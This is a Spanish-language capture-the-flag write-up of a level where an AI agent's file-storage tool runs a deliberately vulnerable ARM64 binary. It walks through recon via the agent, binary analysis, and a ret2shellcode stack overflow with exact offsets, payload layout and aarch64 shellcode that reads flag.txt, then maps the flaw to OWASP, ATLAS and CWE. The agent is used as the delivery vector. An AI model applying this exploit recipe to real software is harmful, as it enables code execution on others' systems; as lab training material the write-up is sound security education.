# Level 1 - The Smashed File Manager

![Pantalla del nivel: "The file manager can only store files. Can you exploit it to read one as well?" Tres tools (debug_info, list_files, store) y un link para descargar el binario del file manager.](../assets/defcon-01-the-smashed-file-01.png)

> El administrador de archivos solo puede almacenar archivos. ¿Es posible explotar esta vulnerabilidad para leerlos también?

> Administrador de archivos listo. Use la opción "listar" para ver los archivos almacenados y "almacenar" para guardar un archivo subido con un nombre. También puede descargar el administrador de archivos aquí: [/level/1/assets/file_manager](https://ctf.arkx.ninja/level/1/assets/file_manager)

A diferencia de los niveles anteriores, este no es sobre el LLM: es **binary exploitation (pwn)**. Las tools del agente están respaldadas por un binario nativo (`file_manager`), y el nivel te deja **descargar ese binario** para analizarlo. El objetivo es leer `flag.txt` cuando el manager, en teoría, solo puede *guardar* archivos. La gracia está en convertir una escritura en una lectura.

### Herramientas
`debug_info`: devuelve información de depuración sobre el file manager.
`list_files`: enumera los archivos del workspace actual.
`store`: almacena un archivo subido con un nombre (máx 20 caracteres).

## Reconocimiento

Pruebo las tres tools para entender el terreno.

`debug_info` me tira el dato que marca el rumbo:

![debug_info: "FileManager V1.0. Created by Dr. McSegfault." y, abajo, "OS Security: **ERROR** ASLR disabled!".](../assets/defcon-01-the-smashed-file-02.png)

"Dr. McSegfault", el nombre del nivel ("Smashed", de stack smashing) y sobre todo **"ASLR disabled"** gritan corrupción de memoria. No es path traversal: es un overflow.

`list_files` me muestra el objetivo:

![list_files: en el workspace hay un solo archivo, flag.txt.](../assets/defcon-01-the-smashed-file-03.png)

Pruebo pedir el contenido directo, para confirmar que no hay atajo:

![Al pedir "read flag.txt", el agente dice que no tiene capacidad de leer: solo tiene debug_info, list_files y store, y no puede abrir ni mostrar el contenido de ningún archivo.](../assets/defcon-01-the-smashed-file-04.png)

Confirmado: no hay tool de lectura. Hay que **convertir `store` (escritura) en una lectura**. Le pido al agente que describa `store` en detalle:

![El agente describe store(name, file_id): corre el binario file_manager pasándole name y file_id tal cual, sin sanitizar, y devuelve el output crudo del binario sin modificar.](../assets/defcon-01-the-smashed-file-05.png)

Dos cosas clave de acá: (1) `store` le pasa mi input **sin sanitizar** al binario; (2) **devuelve el output crudo** del binario. Ese "output crudo" va a ser mi canal para sacar el flag.

## Análisis del binario

Bajo `file_manager` y lo analizo estático (sin ejecutarlo: es un binario que no es mío). Es un **ELF ARM64, non-PIE, sin stripear y con debug_info**, compilado con una pila de defensas apagadas a propósito. Con `objdump`/`nm`/`strings` saco:

- Flags de compilación: **`-fno-stack-protector`** (sin stack canary) y `-O0`.
- Program headers: **`GNU_STACK` es RWX** → el stack es **ejecutable (NX off)**. Sumado al "ASLR disabled" del debug_info y al non-PIE, las direcciones son fijas y el stack corre código.
- Importa `fopen`/`fread`/`fwrite`/`snprintf`, pero **no** `system` ni `gets`.
- Un string delator: **`"File read buffer is at %p"`** → el binario te filtra la dirección del buffer.

Desensamblando `cmd_store(name, path)` aparece el bug. La lógica es:

```
fopen(path) -> ftell (mide el tamaño del archivo) -> fread(buffer, 1, tamaño, f)
```

Hace `fread` del **archivo entero** a un **buffer de stack de tamaño fijo** (en `sp+0x138`), **sin chequear el tamaño**. O sea: **el contenido del archivo que subo es el overflow**. Todas las defensas que normalmente frenan esto (canary, NX, ASLR, PIE) están apagadas, y encima me regalan la dirección del buffer. Receta de libro para **ret2shellcode**: meto shellcode en el archivo, piso un return address para saltar al buffer, y el shellcode lee `flag.txt` y lo imprime.

Geometría exacta (sacada del disassembly):

| Offset desde el buffer | Qué es | Qué le pongo |
| --- | --- | --- |
| 0 | inicio del buffer (= dirección filtrada por el `%p`) | NOP sled + shellcode |
| +0x220 (544) | `FILE*` de origen (se usa en un `fclose` posterior) | 8 bytes en **NULL** (para que saltee el `fclose` y no crashee antes de retornar) |
| +0x230 (560) | return address de `main` | la dirección del buffer (vuelve a mi shellcode) |

Detalle fino: el buffer está *arriba* del return propio de `cmd_store`, así que el overflow no pisa el return de `cmd_store` sino el de **`main`**. Por eso también neutralizo el `FILE*` de origen con NULL, para que la función termine limpia y sea `main` quien, al retornar, salte a mi shellcode.

## Explotación

**1) Leak de la dirección.** Creo un `flag.txt` cualquiera (con `flag test` dentro), lo subo y llamo a `store`. El binario imprime la dirección del buffer:

![store sobre flag.txt: el output incluye "File read buffer is at 0xfffffffff7d8" y "Successfully stored to fm_flag.txt.bin".](../assets/defcon-01-the-smashed-file-06.png)

Como ASLR está off, esa dirección (`0xfffffffff7d8`) es estable entre corridas.

**2) Armo el payload (568 bytes).** El shellcode es aarch64 y hace `openat(AT_FDCWD, "flag.txt", O_RDONLY)` → `read` → `write(stdout)` → `exit`:

```
    adr  x1, flagstr       // &"flag.txt" (PC-relative)
    mov  x0, #-100         // AT_FDCWD
    mov  x2, #0            // O_RDONLY
    mov  x8, #56 ; svc #0  // openat -> fd
    adr  x1, readbuf ; mov x2, #256 ; mov x8, #63 ; svc #0          // read
    mov  x2, x0 ; mov x0, #1 ; adr x1, readbuf ; mov x8, #64 ; svc #0  // write(stdout)
    mov  x0, #0 ; mov x8, #94 ; svc #0   // exit_group
flagstr: .asciz "flag.txt"
```

El archivo final = `[NOP sled de 128 bytes][shellcode][padding]` hasta el offset 544, después `[8 bytes NULL]` (el `FILE*` de origen), `[8 bytes]` (x29) y `[dirección del buffer]` como return de `main`. El NOP sled hace que, aunque la dirección se corra unos bytes, el salto caiga igual en el sled y "resbale" hasta el shellcode.

**3) Lo subo y llamo a `store` con un nombre de 8 caracteres** (`aaaaaaaa`, mismo largo que el `flag.txt` del leak, para que el stack quede idéntico y la dirección coincida). El overflow pisa el return de `main`; al retornar, `main` ejecuta mi shellcode, que imprime el flag. Como `store` devuelve el output crudo, el agente me lo relaya entero:

![store con name "aaaaaaaa" y el payload subido: tras "Successfully stored to fm_aaaaaaaa.bin", el shellcode corre e imprime flag-8f78d7.](../assets/defcon-01-the-smashed-file-07.png)

**Flag:** `flag-8f78d7`


### Lección aprendida: Buffer Overflow

**Para agentes:** nunca asumas que un servidor MCP es seguro. Las tools que aceptan input arbitrario (por ejemplo subida de archivos) pueden exponer binarios vulnerables. Tratá a las tools externas como no confiables: validá lo que llamás y tené cuidado con meterles datos controlados por el usuario.

**Buffer overflow:** el file manager leía archivos a un buffer de tamaño fijo sin chequear límites, lo que permite un stack overflow al guardar archivos más grandes que el buffer. Eso pisó el return address y redirigió la ejecución a shellcode controlado por el atacante.

**Prevención:** los autores del servidor deben validar los tamaños de input y usar funciones seguras (por ejemplo `fread` con límite); habilitar stack canaries y ASLR. Los agentes no deberían confiar ciegamente en el output de las tools ni asumir que las tools sanitizan el input.

> La sección "Lección aprendida" la entrega la propia plataforma ARKX al resolver el nivel; la dejo traducida.

## Mapping

Este nivel es distinto a los de LLM: la vulnerabilidad no está en el modelo sino en el **binario nativo** que la tool del agente ejecuta. El agente es el vector (le paso el payload por `store`), pero el bug es un **stack buffer overflow** clásico, habilitado por defensas apagadas (sin canary, NX off, ASLR off, non-PIE). El resultado es ejecución de código arbitrario (shellcode) que lee el flag.

| Marco | ID | Qué aplica acá |
| --- | --- | --- |
| OWASP Agentic Apps 2026 | [ASI05 Unexpected Code Execution (RCE)](https://genai.owasp.org/agentic-applications-2026/asi05-unexpected-code-execution-rce/) | Se logra ejecución de código arbitrario (shellcode) a través de una tool del agente que corre un binario vulnerable. |
| OWASP LLM Top 10 2025 | [LLM02:2025 Sensitive Information Disclosure](https://genai.owasp.org/llmrisk/llm022025-sensitive-information-disclosure/) | El resultado es la divulgación de `flag.txt`, que el sistema debía proteger. |
| MITRE ATLAS | [AML.T0053 AI Agent Tool Invocation](https://atlas.mitre.org/techniques/AML.T0053) | El exploit se entrega invocando la tool del agente (`store`) con un artefacto malicioso (el archivo con shellcode). |
| CWE | [CWE-121 Stack-based Buffer Overflow](https://cwe.mitre.org/data/definitions/121.html) | El corazón del bug: `fread` del archivo entero a un buffer de stack de tamaño fijo. |
| CWE | [CWE-787 Out-of-bounds Write](https://cwe.mitre.org/data/definitions/787.html) | La escritura fuera de límites que termina pisando el return address de `main`. |
| CWE | [CWE-20 Improper Input Validation](https://cwe.mitre.org/data/definitions/20.html) | No se valida el tamaño del archivo antes de copiarlo al buffer. |